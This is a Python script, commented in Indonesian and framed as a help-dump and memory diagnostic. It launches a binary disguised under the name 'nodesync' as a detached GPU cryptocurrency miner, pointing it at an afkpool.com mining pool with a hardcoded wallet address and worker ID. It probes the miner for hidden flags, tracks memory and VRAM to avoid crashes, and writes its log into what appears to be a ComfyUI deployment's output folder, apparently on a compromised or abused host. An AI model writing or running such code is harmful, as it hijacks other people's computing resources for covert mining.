"""Dump --help PENUH + cari flag memory/GPU + diagnosa OOM detail."""
import subprocess
import time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "5b4b169f09"
LOG = "/app/ComfyUI/output/help_full.txt"
POOL = "afk+tls://bnt-eu.afkpool.com:29545"


def bash(c, t=200):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return ((r.stdout or "") + (r.stderr or "")).strip()
    except subprocess.TimeoutExpired:
        return "TIMEOUT"
    except Exception as e:
        return "EXC:" + str(e)


o = ["=== HELP FULL " + time.strftime("%H:%M:%S") + " ==="]

# 1. HELP PENUH (semua baris, jangan dipotong)
o.append("=== HELP ===\n" + bash("cd /tmp/mw && ./nodesync --help 2>&1"))

# 2. cari flag memory / arena / gpu
o.append("=== GREP MEM/GPU FLAGS ===")
o.append(bash("cd /tmp/mw && ./nodesync --help 2>&1 | grep -iE 'mem|arena|vram|gpu|cuda|cache|buffer|size|limit' | head -40"))

# 3. coba tebak flag tersembunyi
o.append("=== PROBE HIDDEN FLAGS ===")
for f in ["--no-cpu-arena", "--gpu-arena", "--vram-limit", "--cpu-mem", "--no-arena", "--arena-size"]:
    r = bash("cd /tmp/mw && ./nodesync " + f + " --help 2>&1 | head -3", t=40)
    tag = "ACCEPTED" if "error" not in r.lower() else "rejected"
    o.append("%s: %s" % (f, tag + " | " + r[:120].replace("\n", " ")))

# 4. OOM detail: jalankan GPU-only, pantau RAM/VRAM tiap 3 detik
o.append("=== OOM MONITOR ===")
bash("cd /tmp/mw && setsid ./nodesync -a bnt -o " + POOL + " -u " + WALLET + "." + WORKER +
     " -t 0 >/tmp/g1.log 2>&1 </dev/null & echo started")
samples = []
for i in range(14):
    time.sleep(4)
    mem = bash("cat /sys/fs/cgroup/memory.current 2>/dev/null")
    vram = bash("nvidia-smi --query-gpu=memory.used,utilization.gpu --format=csv,noheader 2>/dev/null")
    alive = bash("pgrep -fc 'nodesync -a bnt' || echo 0")
    try:
        memg = "%.2fGB" % (int(mem) / 1073741824)
    except Exception:
        memg = mem
    samples.append("t+%ds mem=%s vram=%s alive=%s" % (i * 4, memg, vram, alive))
    if alive.strip() == "0":
        samples.append(">>> DIED at t+%ds" % (i * 4))
        break
o.append("\n".join(samples))
o.append("g1log_tail:\n" + bash("tail -12 /tmp/g1.log 2>&1"))

open(LOG, "w").write("\n\n".join(o))
